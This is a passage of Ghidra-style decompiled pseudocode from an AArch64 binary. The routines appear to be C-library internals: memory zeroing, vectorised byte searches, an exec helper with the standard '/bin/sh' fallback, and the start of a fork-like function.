      FUN_00431204(puVar6);
      goto LAB_00439328;
    }
    if (*puVar1 == '\0') goto joined_r0x004393f4;
  }
  if (((uint)puVar7[1] >> 1 & 1) == 0) {
    param_1 = puVar7[1] & 0xfffffffffffffff8;
    if ((DAT_00533a90 == 0) && (puVar10 == puVar7 && uVar9 < param_1)) {
      param_1 = uVar9;
    }
    param_1 = param_1 - 8;
    if (0x4f < param_1) goto LAB_00439478;
    uVar9 = (ulong)((int)(param_1 >> 3) - 2);
    puVar3[2] = 0;
    *puVar3 = 0;
    puVar3[1] = 0;
    puVar3[uVar9] = 0;
    (puVar3 + uVar9)[1] = 0;
    if (5 < param_1 >> 3) {
      puVar3[3] = 0;
      puVar3[4] = 0;
      puVar3[uVar9 - 2] = 0;
      puVar3[uVar9 - 1] = 0;
      return puVar3;
    }
  }
  else if (DAT_00533a90 != 0) {
LAB_00439478:
    puVar7 = (undefined8 *)thunk_FUN_00400290(puVar3,0,param_1);
    return puVar7;
  }
  return puVar3;
}

// ---- FUN_0043c200 @ 0043c200 ----

long FUN_0043c200(ulong param_1,byte param_2)

{
  long lVar1;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  ulong uVar5;
  undefined8 *puVar6;
  undefined8 *puVar7;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  byte bVar15;
  undefined8 uVar8;
  byte bVar17;
  byte bVar18;
  byte bVar19;
  byte bVar20;
  byte bVar21;
  byte bVar22;
  byte bVar23;
  undefined8 uVar16;
  undefined1 auVar24 [16];
  undefined1 auVar25 [16];
  byte bVar26;
  byte bVar27;
  byte bVar28;
  byte bVar29;
  byte bVar30;
  byte bVar31;
  byte bVar32;
  byte bVar33;
  byte bVar34;
  byte bVar35;
  byte bVar36;
  byte bVar37;
  byte bVar38;
  byte bVar39;
  byte bVar40;
  byte bVar41;
  undefined1 auVar42 [16];
  
  puVar6 = (undefined8 *)(param_1 & 0xfffffffffffffff0);
  uVar8 = *puVar6;
  uVar16 = puVar6[1];
  auVar24[0] = -((byte)uVar8 == 0);
  bVar9 = (byte)((ulong)uVar8 >> 8);
  auVar24[1] = -(bVar9 == 0);
  bVar10 = (byte)((ulong)uVar8 >> 0x10);
  auVar24[2] = -(bVar10 == 0);
  bVar11 = (byte)((ulong)uVar8 >> 0x18);
  auVar24[3] = -(bVar11 == 0);
  bVar12 = (byte)((ulong)uVar8 >> 0x20);
  auVar24[4] = -(bVar12 == 0);
  bVar13 = (byte)((ulong)uVar8 >> 0x28);
  auVar24[5] = -(bVar13 == 0);
  bVar14 = (byte)((ulong)uVar8 >> 0x30);
  auVar24[6] = -(bVar14 == 0);
  bVar15 = (byte)((ulong)uVar8 >> 0x38);
  auVar24[7] = -(bVar15 == 0);
  auVar24[8] = -((byte)uVar16 == 0);
  bVar17 = (byte)((ulong)uVar16 >> 8);
  auVar24[9] = -(bVar17 == 0);
  bVar18 = (byte)((ulong)uVar16 >> 0x10);
  auVar24[10] = -(bVar18 == 0);
  bVar19 = (byte)((ulong)uVar16 >> 0x18);
  auVar24[0xb] = -(bVar19 == 0);
  bVar20 = (byte)((ulong)uVar16 >> 0x20);
  auVar24[0xc] = -(bVar20 == 0);
  bVar21 = (byte)((ulong)uVar16 >> 0x28);
  auVar24[0xd] = -(bVar21 == 0);
  bVar22 = (byte)((ulong)uVar16 >> 0x30);
  auVar24[0xe] = -(bVar22 == 0);
  bVar23 = (byte)((ulong)uVar16 >> 0x38);
  auVar24[0xf] = -(bVar23 == 0);
  auVar42[1] = -(bVar9 == param_2);
  auVar42[0] = -((byte)uVar8 == param_2);
  auVar42[2] = -(bVar10 == param_2);
  auVar42[3] = -(bVar11 == param_2);
  auVar42[4] = -(bVar12 == param_2);
  auVar42[5] = -(bVar13 == param_2);
  auVar42[6] = -(bVar14 == param_2);
  auVar42[7] = -(bVar15 == param_2);
  auVar42[8] = -((byte)uVar16 == param_2);
  auVar42[9] = -(bVar17 == param_2);
  auVar42[10] = -(bVar18 == param_2);
  auVar42[0xb] = -(bVar19 == param_2);
  auVar42[0xc] = -(bVar20 == param_2);
  auVar42[0xd] = -(bVar21 == param_2);
  auVar42[0xe] = -(bVar22 == param_2);
  auVar42[0xf] = -(bVar23 == param_2);
  auVar3[8] = 0x33;
  auVar3._0_8_ = 0x3333333333333333;
  auVar3[9] = 0x33;
  auVar3[10] = 0x33;
  auVar3[0xb] = 0x33;
  auVar3[0xc] = 0x33;
  auVar3[0xd] = 0x33;
  auVar3[0xe] = 0x33;
  auVar3[0xf] = 0x33;
  auVar24 = auVar24 ^ (auVar24 ^ auVar42) & auVar3;
  uVar5 = CONCAT17((char)(auVar24._14_2_ >> 4),
                   CONCAT16((char)(auVar24._12_2_ >> 4),
                            CONCAT15((char)(auVar24._10_2_ >> 4),
                                     CONCAT14((char)(auVar24._8_2_ >> 4),
                                              CONCAT13((char)(auVar24._6_2_ >> 4),
                                                       CONCAT12((char)(auVar24._4_2_ >> 4),
                                                                CONCAT11((char)(auVar24._2_2_ >> 4),
                                                                         (char)(auVar24._0_2_ >> 4))
                                                               )))))) >> ((param_1 & 0xf) << 2);
  if (uVar5 != 0) {
    uVar5 = (uVar5 & 0xaaaaaaaaaaaaaaaa) >> 1 | (uVar5 & 0x5555555555555555) << 1;
    uVar5 = (uVar5 & 0xcccccccccccccccc) >> 2 | (uVar5 & 0x3333333333333333) << 2;
    uVar5 = (uVar5 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar5 & 0xf0f0f0f0f0f0f0f) << 4;
    uVar5 = (uVar5 & 0xff00ff00ff00ff00) >> 8 | (uVar5 & 0xff00ff00ff00ff) << 8;
    uVar5 = (uVar5 & 0xffff0000ffff0000) >> 0x10 | (uVar5 & 0xffff0000ffff) << 0x10;
    uVar5 = LZCOUNT(uVar5 >> 0x20 | uVar5 << 0x20);
    lVar1 = param_1 + (uVar5 >> 2);
    if ((uVar5 & 2) != 0) {
      lVar1 = 0;
    }
    return lVar1;
  }
  do {
    puVar7 = puVar6;
    uVar16 = puVar7[3];
    uVar8 = puVar7[2];
    bVar26 = -((byte)uVar8 == param_2);
    bVar9 = (byte)((ulong)uVar8 >> 8);
    bVar27 = -(bVar9 == param_2);
    bVar10 = (byte)((ulong)uVar8 >> 0x10);
    bVar28 = -(bVar10 == param_2);
    bVar11 = (byte)((ulong)uVar8 >> 0x18);
    bVar29 = -(bVar11 == param_2);
    bVar12 = (byte)((ulong)uVar8 >> 0x20);
    bVar30 = -(bVar12 == param_2);
    bVar13 = (byte)((ulong)uVar8 >> 0x28);
    bVar31 = -(bVar13 == param_2);
    bVar14 = (byte)((ulong)uVar8 >> 0x30);
    bVar32 = -(bVar14 == param_2);
    bVar15 = (byte)((ulong)uVar8 >> 0x38);
    bVar33 = -(bVar15 == param_2);
    bVar34 = -((byte)uVar16 == param_2);
    bVar17 = (byte)((ulong)uVar16 >> 8);
    bVar35 = -(bVar17 == param_2);
    bVar18 = (byte)((ulong)uVar16 >> 0x10);
    bVar36 = -(bVar18 == param_2);
    bVar19 = (byte)((ulong)uVar16 >> 0x18);
    bVar37 = -(bVar19 == param_2);
    bVar20 = (byte)((ulong)uVar16 >> 0x20);
    bVar38 = -(bVar20 == param_2);
    bVar21 = (byte)((ulong)uVar16 >> 0x28);
    bVar39 = -(bVar21 == param_2);
    bVar22 = (byte)((ulong)uVar16 >> 0x30);
    bVar40 = -(bVar22 == param_2);
    bVar23 = (byte)((ulong)uVar16 >> 0x38);
    bVar41 = -(bVar23 == param_2);
    auVar25[0] = -((byte)uVar8 <= bVar26);
    auVar25[1] = -(bVar9 <= bVar27);
    auVar25[2] = -(bVar10 <= bVar28);
    auVar25[3] = -(bVar11 <= bVar29);
    auVar25[4] = -(bVar12 <= bVar30);
    auVar25[5] = -(bVar13 <= bVar31);
    auVar25[6] = -(bVar14 <= bVar32);
    auVar25[7] = -(bVar15 <= bVar33);
    auVar25[8] = -((byte)uVar16 <= bVar34);
    auVar25[9] = -(bVar17 <= bVar35);
    auVar25[10] = -(bVar18 <= bVar36);
    auVar25[0xb] = -(bVar19 <= bVar37);
    auVar25[0xc] = -(bVar20 <= bVar38);
    auVar25[0xd] = -(bVar21 <= bVar39);
    auVar25[0xe] = -(bVar22 <= bVar40);
    auVar25[0xf] = -(bVar23 <= bVar41);
    auVar42 = NEON_umaxp(auVar25,auVar25,1);
    if (auVar42._0_8_ != 0) goto LAB_0043c284;
    uVar16 = puVar7[5];
    uVar8 = puVar7[4];
    bVar26 = -((byte)uVar8 == param_2);
    bVar9 = (byte)((ulong)uVar8 >> 8);
    bVar27 = -(bVar9 == param_2);
    bVar10 = (byte)((ulong)uVar8 >> 0x10);
    bVar28 = -(bVar10 == param_2);
    bVar11 = (byte)((ulong)uVar8 >> 0x18);
    bVar29 = -(bVar11 == param_2);
    bVar12 = (byte)((ulong)uVar8 >> 0x20);
    bVar30 = -(bVar12 == param_2);
    bVar13 = (byte)((ulong)uVar8 >> 0x28);
    bVar31 = -(bVar13 == param_2);
    bVar14 = (byte)((ulong)uVar8 >> 0x30);
    bVar32 = -(bVar14 == param_2);
    bVar15 = (byte)((ulong)uVar8 >> 0x38);
    bVar33 = -(bVar15 == param_2);
    bVar34 = -((byte)uVar16 == param_2);
    bVar17 = (byte)((ulong)uVar16 >> 8);
    bVar35 = -(bVar17 == param_2);
    bVar18 = (byte)((ulong)uVar16 >> 0x10);
    bVar36 = -(bVar18 == param_2);
    bVar19 = (byte)((ulong)uVar16 >> 0x18);
    bVar37 = -(bVar19 == param_2);
    bVar20 = (byte)((ulong)uVar16 >> 0x20);
    bVar38 = -(bVar20 == param_2);
    bVar21 = (byte)((ulong)uVar16 >> 0x28);
    bVar39 = -(bVar21 == param_2);
    bVar22 = (byte)((ulong)uVar16 >> 0x30);
    bVar40 = -(bVar22 == param_2);
    bVar23 = (byte)((ulong)uVar16 >> 0x38);
    bVar41 = -(bVar23 == param_2);
    auVar25[0] = -((byte)uVar8 <= bVar26);
    auVar25[1] = -(bVar9 <= bVar27);
    auVar25[2] = -(bVar10 <= bVar28);
    auVar25[3] = -(bVar11 <= bVar29);
    auVar25[4] = -(bVar12 <= bVar30);
    auVar25[5] = -(bVar13 <= bVar31);
    auVar25[6] = -(bVar14 <= bVar32);
    auVar25[7] = -(bVar15 <= bVar33);
    auVar25[8] = -((byte)uVar16 <= bVar34);
    auVar25[9] = -(bVar17 <= bVar35);
    auVar25[10] = -(bVar18 <= bVar36);
    auVar25[0xb] = -(bVar19 <= bVar37);
    auVar25[0xc] = -(bVar20 <= bVar38);
    auVar25[0xd] = -(bVar21 <= bVar39);
    auVar25[0xe] = -(bVar22 <= bVar40);
    auVar25[0xf] = -(bVar23 <= bVar41);
    auVar42 = NEON_umaxp(auVar25,auVar25,1);
    puVar6 = puVar7 + 4;
  } while (auVar42._0_8_ == 0);
  puVar7 = puVar7 + 2;
LAB_0043c284:
  auVar2[1] = bVar27;
  auVar2[0] = bVar26;
  auVar2[2] = bVar28;
  auVar2[3] = bVar29;
  auVar2[4] = bVar30;
  auVar2[5] = bVar31;
  auVar2[6] = bVar32;
  auVar2[7] = bVar33;
  auVar2[8] = bVar34;
  auVar2[9] = bVar35;
  auVar2[10] = bVar36;
  auVar2[0xb] = bVar37;
  auVar2[0xc] = bVar38;
  auVar2[0xd] = bVar39;
  auVar2[0xe] = bVar40;
  auVar2[0xf] = bVar41;
  auVar4[8] = 0x33;
  auVar4._0_8_ = 0x3333333333333333;
  auVar4[9] = 0x33;
  auVar4[10] = 0x33;
  auVar4[0xb] = 0x33;
  auVar4[0xc] = 0x33;
  auVar4[0xd] = 0x33;
  auVar4[0xe] = 0x33;
  auVar4[0xf] = 0x33;
  auVar25 = auVar25 ^ (auVar25 ^ auVar2) & auVar4;
  uVar5 = CONCAT17((char)(auVar25._14_2_ >> 4),
                   CONCAT16((char)(auVar25._12_2_ >> 4),
                            CONCAT15((char)(auVar25._10_2_ >> 4),
                                     CONCAT14((char)(auVar25._8_2_ >> 4),
                                              CONCAT13((char)(auVar25._6_2_ >> 4),
                                                       CONCAT12((char)(auVar25._4_2_ >> 4),
                                                                CONCAT11((char)(auVar25._2_2_ >> 4),
                                                                         (char)(auVar25._0_2_ >> 4))
                                                               ))))));
  uVar5 = (uVar5 & 0xaaaaaaaaaaaaaaaa) >> 1 | (uVar5 & 0x5555555555555555) << 1;
  uVar5 = (uVar5 & 0xcccccccccccccccc) >> 2 | (uVar5 & 0x3333333333333333) << 2;
  uVar5 = (uVar5 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar5 & 0xf0f0f0f0f0f0f0f) << 4;
  uVar5 = (uVar5 & 0xff00ff00ff00ff00) >> 8 | (uVar5 & 0xff00ff00ff00ff) << 8;
  uVar5 = (uVar5 & 0xffff0000ffff0000) >> 0x10 | (uVar5 & 0xffff0000ffff) << 0x10;
  uVar5 = LZCOUNT(uVar5 >> 0x20 | uVar5 << 0x20);
  lVar1 = (long)puVar7 + (uVar5 >> 2) + 0x10;
  if ((uVar5 & 2) != 0) {
    lVar1 = 0;
  }
  return lVar1;
}

// ---- FUN_0043c2c0 @ 0043c2c0 ----

long FUN_0043c2c0(ulong param_1,byte param_2)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  ulong uVar4;
  undefined8 *puVar5;
  undefined8 *puVar6;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  undefined8 uVar7;
  byte bVar16;
  byte bVar17;
  byte bVar18;
  byte bVar19;
  byte bVar20;
  byte bVar21;
  byte bVar22;
  undefined8 uVar15;
  char cVar23;
  char cVar24;
  char cVar25;
  char cVar26;
  char cVar27;
  char cVar28;
  char cVar29;
  char cVar30;
  char cVar31;
  char cVar32;
  char cVar33;
  char cVar34;
  char cVar35;
  char cVar36;
  char cVar37;
  char cVar38;
  undefined1 auVar39 [16];
  
  puVar5 = (undefined8 *)(param_1 & 0xfffffffffffffff0);
  uVar7 = *puVar5;
  uVar15 = puVar5[1];
  bVar8 = (byte)((ulong)uVar7 >> 8);
  bVar9 = (byte)((ulong)uVar7 >> 0x10);
  bVar10 = (byte)((ulong)uVar7 >> 0x18);
  bVar11 = (byte)((ulong)uVar7 >> 0x20);
  bVar12 = (byte)((ulong)uVar7 >> 0x28);
  bVar13 = (byte)((ulong)uVar7 >> 0x30);
  bVar14 = (byte)((ulong)uVar7 >> 0x38);
  bVar16 = (byte)((ulong)uVar15 >> 8);
  bVar17 = (byte)((ulong)uVar15 >> 0x10);
  bVar18 = (byte)((ulong)uVar15 >> 0x18);
  bVar19 = (byte)((ulong)uVar15 >> 0x20);
  bVar20 = (byte)((ulong)uVar15 >> 0x28);
  bVar21 = (byte)((ulong)uVar15 >> 0x30);
  bVar22 = (byte)((ulong)uVar15 >> 0x38);
  uVar4 = CONCAT17((char)(CONCAT11(-(bVar22 <= (byte)-(bVar22 == param_2)),
                                   -(bVar21 <= (byte)-(bVar21 == param_2))) >> 4),
                   CONCAT16((char)(CONCAT11(-(bVar20 <= (byte)-(bVar20 == param_2)),
                                            -(bVar19 <= (byte)-(bVar19 == param_2))) >> 4),
                            CONCAT15((char)(CONCAT11(-(bVar18 <= (byte)-(bVar18 == param_2)),
                                                     -(bVar17 <= (byte)-(bVar17 == param_2))) >> 4),
                                     CONCAT14((char)(CONCAT11(-(bVar16 <= (byte)-(bVar16 == param_2)
                                                               ),-((byte)uVar15 <=
                                                                  (byte)-((byte)uVar15 == param_2)))
                                                    >> 4),
                                              CONCAT13((char)(CONCAT11(-(bVar14 <=
                                                                        (byte)-(bVar14 == param_2)),
                                                                       -(bVar13 <=
                                                                        (byte)-(bVar13 == param_2)))
                                                             >> 4),
                                                       CONCAT12((char)(CONCAT11(-(bVar12 <=
                                                                                 (byte)-(bVar12 ==
                                                                                        param_2)),
                                                                                -(bVar11 <=
                                                                                 (byte)-(bVar11 ==
                                                                                        param_2)))
                                                                      >> 4),
                                                                CONCAT11((char)(CONCAT11(-(bVar10 <=
                                                                                          (byte)-(
                                                  bVar10 == param_2)),
                                                  -(bVar9 <= (byte)-(bVar9 == param_2))) >> 4),
                                                  (char)(CONCAT11(-(bVar8 <= (byte)-(bVar8 == 
                                                  param_2)),
                                                  -((byte)uVar7 <= (byte)-((byte)uVar7 == param_2)))
                                                  >> 4)))))))) >> ((param_1 & 0xf) << 2);
  if (uVar4 != 0) {
    uVar4 = (uVar4 & 0xaaaaaaaaaaaaaaaa) >> 1 | (uVar4 & 0x5555555555555555) << 1;
    uVar4 = (uVar4 & 0xcccccccccccccccc) >> 2 | (uVar4 & 0x3333333333333333) << 2;
    uVar4 = (uVar4 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar4 & 0xf0f0f0f0f0f0f0f) << 4;
    uVar4 = (uVar4 & 0xff00ff00ff00ff00) >> 8 | (uVar4 & 0xff00ff00ff00ff) << 8;
    uVar4 = (uVar4 & 0xffff0000ffff0000) >> 0x10 | (uVar4 & 0xffff0000ffff) << 0x10;
    return param_1 + ((ulong)LZCOUNT(uVar4 >> 0x20 | uVar4 << 0x20) >> 2);
  }
  do {
    puVar6 = puVar5;
    uVar15 = puVar6[3];
    uVar7 = puVar6[2];
    bVar8 = (byte)((ulong)uVar7 >> 8);
    bVar9 = (byte)((ulong)uVar7 >> 0x10);
    bVar10 = (byte)((ulong)uVar7 >> 0x18);
    bVar11 = (byte)((ulong)uVar7 >> 0x20);
    bVar12 = (byte)((ulong)uVar7 >> 0x28);
    bVar13 = (byte)((ulong)uVar7 >> 0x30);
    bVar14 = (byte)((ulong)uVar7 >> 0x38);
    bVar16 = (byte)((ulong)uVar15 >> 8);
    bVar17 = (byte)((ulong)uVar15 >> 0x10);
    bVar18 = (byte)((ulong)uVar15 >> 0x18);
    bVar19 = (byte)((ulong)uVar15 >> 0x20);
    bVar20 = (byte)((ulong)uVar15 >> 0x28);
    bVar21 = (byte)((ulong)uVar15 >> 0x30);
    bVar22 = (byte)((ulong)uVar15 >> 0x38);
    cVar23 = -((byte)uVar7 <= (byte)-((byte)uVar7 == param_2));
    cVar24 = -(bVar8 <= (byte)-(bVar8 == param_2));
    cVar25 = -(bVar9 <= (byte)-(bVar9 == param_2));
    cVar26 = -(bVar10 <= (byte)-(bVar10 == param_2));
    cVar27 = -(bVar11 <= (byte)-(bVar11 == param_2));
    cVar28 = -(bVar12 <= (byte)-(bVar12 == param_2));
    cVar29 = -(bVar13 <= (byte)-(bVar13 == param_2));
    cVar30 = -(bVar14 <= (byte)-(bVar14 == param_2));
    cVar31 = -((byte)uVar15 <= (byte)-((byte)uVar15 == param_2));
    cVar32 = -(bVar16 <= (byte)-(bVar16 == param_2));
    cVar33 = -(bVar17 <= (byte)-(bVar17 == param_2));
    cVar34 = -(bVar18 <= (byte)-(bVar18 == param_2));
    cVar35 = -(bVar19 <= (byte)-(bVar19 == param_2));
    cVar36 = -(bVar20 <= (byte)-(bVar20 == param_2));
    cVar37 = -(bVar21 <= (byte)-(bVar21 == param_2));
    cVar38 = -(bVar22 <= (byte)-(bVar22 == param_2));
    auVar39[1] = cVar24;
    auVar39[0] = cVar23;
    auVar39[2] = cVar25;
    auVar39[3] = cVar26;
    auVar39[4] = cVar27;
    auVar39[5] = cVar28;
    auVar39[6] = cVar29;
    auVar39[7] = cVar30;
    auVar39[8] = cVar31;
    auVar39[9] = cVar32;
    auVar39[10] = cVar33;
    auVar39[0xb] = cVar34;
    auVar39[0xc] = cVar35;
    auVar39[0xd] = cVar36;
    auVar39[0xe] = cVar37;
    auVar39[0xf] = cVar38;
    auVar1[1] = cVar24;
    auVar1[0] = cVar23;
    auVar1[2] = cVar25;
    auVar1[3] = cVar26;
    auVar1[4] = cVar27;
    auVar1[5] = cVar28;
    auVar1[6] = cVar29;
    auVar1[7] = cVar30;
    auVar1[8] = cVar31;
    auVar1[9] = cVar32;
    auVar1[10] = cVar33;
    auVar1[0xb] = cVar34;
    auVar1[0xc] = cVar35;
    auVar1[0xd] = cVar36;
    auVar1[0xe] = cVar37;
    auVar1[0xf] = cVar38;
    auVar39 = NEON_umaxp(auVar39,auVar1,1);
    if (auVar39._0_8_ != 0) goto LAB_0043c334;
    uVar15 = puVar6[5];
    uVar7 = puVar6[4];
    bVar8 = (byte)((ulong)uVar7 >> 8);
    bVar9 = (byte)((ulong)uVar7 >> 0x10);
    bVar10 = (byte)((ulong)uVar7 >> 0x18);
    bVar11 = (byte)((ulong)uVar7 >> 0x20);
    bVar12 = (byte)((ulong)uVar7 >> 0x28);
    bVar13 = (byte)((ulong)uVar7 >> 0x30);
    bVar14 = (byte)((ulong)uVar7 >> 0x38);
    bVar16 = (byte)((ulong)uVar15 >> 8);
    bVar17 = (byte)((ulong)uVar15 >> 0x10);
    bVar18 = (byte)((ulong)uVar15 >> 0x18);
    bVar19 = (byte)((ulong)uVar15 >> 0x20);
    bVar20 = (byte)((ulong)uVar15 >> 0x28);
    bVar21 = (byte)((ulong)uVar15 >> 0x30);
    bVar22 = (byte)((ulong)uVar15 >> 0x38);
    cVar23 = -((byte)uVar7 <= (byte)-((byte)uVar7 == param_2));
    cVar24 = -(bVar8 <= (byte)-(bVar8 == param_2));
    cVar25 = -(bVar9 <= (byte)-(bVar9 == param_2));
    cVar26 = -(bVar10 <= (byte)-(bVar10 == param_2));
    cVar27 = -(bVar11 <= (byte)-(bVar11 == param_2));
    cVar28 = -(bVar12 <= (byte)-(bVar12 == param_2));
    cVar29 = -(bVar13 <= (byte)-(bVar13 == param_2));
    cVar30 = -(bVar14 <= (byte)-(bVar14 == param_2));
    cVar31 = -((byte)uVar15 <= (byte)-((byte)uVar15 == param_2));
    cVar32 = -(bVar16 <= (byte)-(bVar16 == param_2));
    cVar33 = -(bVar17 <= (byte)-(bVar17 == param_2));
    cVar34 = -(bVar18 <= (byte)-(bVar18 == param_2));
    cVar35 = -(bVar19 <= (byte)-(bVar19 == param_2));
    cVar36 = -(bVar20 <= (byte)-(bVar20 == param_2));
    cVar37 = -(bVar21 <= (byte)-(bVar21 == param_2));
    cVar38 = -(bVar22 <= (byte)-(bVar22 == param_2));
    auVar2[1] = cVar24;
    auVar2[0] = cVar23;
    auVar2[2] = cVar25;
    auVar2[3] = cVar26;
    auVar2[4] = cVar27;
    auVar2[5] = cVar28;
    auVar2[6] = cVar29;
    auVar2[7] = cVar30;
    auVar2[8] = cVar31;
    auVar2[9] = cVar32;
    auVar2[10] = cVar33;
    auVar2[0xb] = cVar34;
    auVar2[0xc] = cVar35;
    auVar2[0xd] = cVar36;
    auVar2[0xe] = cVar37;
    auVar2[0xf] = cVar38;
    auVar3[1] = cVar24;
    auVar3[0] = cVar23;
    auVar3[2] = cVar25;
    auVar3[3] = cVar26;
    auVar3[4] = cVar27;
    auVar3[5] = cVar28;
    auVar3[6] = cVar29;
    auVar3[7] = cVar30;
    auVar3[8] = cVar31;
    auVar3[9] = cVar32;
    auVar3[10] = cVar33;
    auVar3[0xb] = cVar34;
    auVar3[0xc] = cVar35;
    auVar3[0xd] = cVar36;
    auVar3[0xe] = cVar37;
    auVar3[0xf] = cVar38;
    auVar39 = NEON_umaxp(auVar2,auVar3,1);
    puVar5 = puVar6 + 4;
  } while (auVar39._0_8_ == 0);
  puVar6 = puVar6 + 2;
LAB_0043c334:
  uVar4 = CONCAT17((char)(CONCAT11(cVar38,cVar37) >> 4),
                   CONCAT16((char)(CONCAT11(cVar36,cVar35) >> 4),
                            CONCAT15((char)(CONCAT11(cVar34,cVar33) >> 4),
                                     CONCAT14((char)(CONCAT11(cVar32,cVar31) >> 4),
                                              CONCAT13((char)(CONCAT11(cVar30,cVar29) >> 4),
                                                       CONCAT12((char)(CONCAT11(cVar28,cVar27) >> 4)
                                                                ,CONCAT11((char)(CONCAT11(cVar26,
                                                  cVar25) >> 4),(char)(CONCAT11(cVar24,cVar23) >> 4)
                                                  )))))));
  uVar4 = (uVar4 & 0xaaaaaaaaaaaaaaaa) >> 1 | (uVar4 & 0x5555555555555555) << 1;
  uVar4 = (uVar4 & 0xcccccccccccccccc) >> 2 | (uVar4 & 0x3333333333333333) << 2;
  uVar4 = (uVar4 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar4 & 0xf0f0f0f0f0f0f0f) << 4;
  uVar4 = (uVar4 & 0xff00ff00ff00ff00) >> 8 | (uVar4 & 0xff00ff00ff00ff) << 8;
  uVar4 = (uVar4 & 0xffff0000ffff0000) >> 0x10 | (uVar4 & 0xffff0000ffff) << 0x10;
  return (long)puVar6 + ((ulong)LZCOUNT(uVar4 >> 0x20 | uVar4 << 0x20) >> 2) + 0x10;
}

// ---- FUN_00440fa0 @ 00440fa0 ----

void FUN_00440fa0(undefined8 param_1,long *param_2,undefined8 param_3)

{
  ulong uVar1;
  long lVar2;
  undefined1 *puVar3;
  undefined1 *puVar4;
  ulong uVar6;
  char **ppcVar7;
  undefined *puVar8;
  undefined1 auStack_70 [24];
  undefined8 local_58;
  undefined *puStack_50;
  char **local_48;
  char *local_40;
  undefined8 uStack_38;
  long local_28;
  undefined1 *puVar5;
  
  puVar4 = auStack_70;
  puVar5 = auStack_70;
  local_28 = *(long *)PTR_DAT_0051fb38;
  uVar6 = 0;
  if (*param_2 != 0) {
LAB_00440fec:
    uVar1 = uVar6 + 1;
    if (param_2[uVar1] != 0) goto LAB_00440fe4;
    uVar6 = (ulong)((int)uVar6 + 3) * 8 + 0xf;
    puVar3 = auStack_70;
    while (puVar5 != auStack_70 + -(uVar6 & 0xfffff0000)) {
      puVar4 = puVar3 + -0x10000;
      *(undefined8 *)(puVar3 + -0xfc00) = 0;
      puVar5 = puVar3 + -0x10000;
      puVar3 = puVar3 + -0x10000;
    }
    uVar6 = uVar6 & 0xfff0;
    lVar2 = -uVar6;
    *(undefined8 *)(puVar4 + lVar2) = 0;
    if (0x3ff < uVar6) {
      *(undefined8 *)(puVar4 + lVar2 + 0x400) = 0;
      ppcVar7 = (char **)(puVar4 + lVar2 + 0x10);
      *ppcVar7 = "/bin/sh";
      *(undefined8 *)(puVar4 + lVar2 + 0x18) = param_1;
      if (uVar1 != 1) goto LAB_0044109c;
      goto LAB_00441054;
    }
    ppcVar7 = (char **)(puVar4 + lVar2 + 0x10);
    *ppcVar7 = "/bin/sh";
    *(undefined8 *)(puVar4 + lVar2 + 0x18) = param_1;
    if (uVar1 == 1) goto LAB_00441054;
LAB_0044109c:
    local_48 = (char **)(puVar4 + lVar2 + 0x10);
    puStack_50 = &DAT_004d8000;
    local_58 = param_3;
    thunk_FUN_00400290(puVar4 + lVar2 + 0x20,param_2 + 1,(uVar1 & 0xffffffff) << 3);
    ppcVar7 = local_48;
    puVar8 = puStack_50;
    param_3 = local_58;
    goto LAB_00441058;
  }
  ppcVar7 = &local_40;
  local_40 = "/bin/sh";
  uStack_38 = param_1;
LAB_00441054:
  ppcVar7[2] = (char *)0x0;
  puVar8 = &DAT_004d8000;
LAB_00441058:
  FUN_00440f80(puVar8 + 0xfd8,ppcVar7,param_3);
LAB_0044106c:
  if (local_28 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_28 - *(long *)PTR_DAT_0051fb38);
LAB_00440fe4:
  uVar6 = uVar1;
  if (uVar1 == 0x7ffffffe) goto LAB_004410e0;
  goto LAB_00440fec;
LAB_004410e0:
  lVar2 = tpidr_el0;
  *(undefined4 *)(lVar2 + 0x50) = 7;
  goto LAB_0044106c;
}

// ---- FUN_00441480 @ 00441480 ----

int FUN_00441480(void)

{
  undefined *puVar1;
  undefined *puVar2;
  char cVar3;
  bool bVar4;
  bool bVar5;
  int iVar6;
  undefined8 uVar7;
  ulong uVar8;
  long lVar9;
  uint *puVar10;
  long lVar11;
  long *plVar12;
  long *plVar13;
  long *plVar14;
  undefined8 *puVar15;
  long *plVar16;
  undefined4 uVar17;
  long *plVar18;
  undefined1 auStack_130 [200];
  long local_68;
  
  cVar3 = DAT_00521260;
  local_68 = *(long *)PTR_DAT_0051fb38;
  bVar4 = DAT_00521260 == '\0';
  uVar7 = FUN_00441d40(bVar4,0);
  if (cVar3 == '\0') {
    if (PTR_FUN_0051fda8 != (undefined *)0x0) {
      FUN_00482640(auStack_130);
    }
    FUN_00474b64();
    FUN_00430580();
    if (PTR_FUN_0051fcf8 == (undefined *)0x0) {
      iVar6 = FUN_0047a780();
    }
    else {
      FUN_0043954c();
      iVar6 = FUN_0047a780();
    }
    if (iVar6 != 0) {
      lVar9 = tpidr_el0;
      uVar17 = *(undefined4 *)(lVar9 + 0x50);
      if (PTR_FUN_0051ff58 != (undefined *)0x0) {
        FUN_004395cc();
      }
      FUN_00430640();
      FUN_00474c20();
      goto LAB_00441794;
    }
    DAT_00533a40 = DAT_00533a40 + 4;
    DAT_00520970 = 1;
    *(undefined4 *)PTR_DAT_0051fb88 = 0;
    DAT_00533a48 = 0;
    if (PTR_FUN_0051fbb0 != (undefined *)0x0) {
      FUN_004648e0();
    }
    if (PTR_FUN_0051fe60 != (undefined *)0x0) {
      FUN_0041e760();
    }
    if (PTR_FUN_0051fd88 != (undefined *)0x0) {
      FUN_00439660();
    }
    for (lVar9 = FUN_00430500(); lVar11 = FUN_00430520(), lVar9 != lVar11;
        lVar9 = FUN_00430540(lVar9)) {
      puVar10 = (uint *)FUN_00430560(lVar9);
      if ((*puVar10 >> 0xf & 1) == 0) {
        lVar11 = FUN_00430560(lVar9);
        puVar15 = *(undefined8 **)(lVar11 + 0x88);
        *puVar15 = 0;
        puVar15[1] = 0;
      }
    }
    FUN_004306c8();
    FUN_00474ca4();
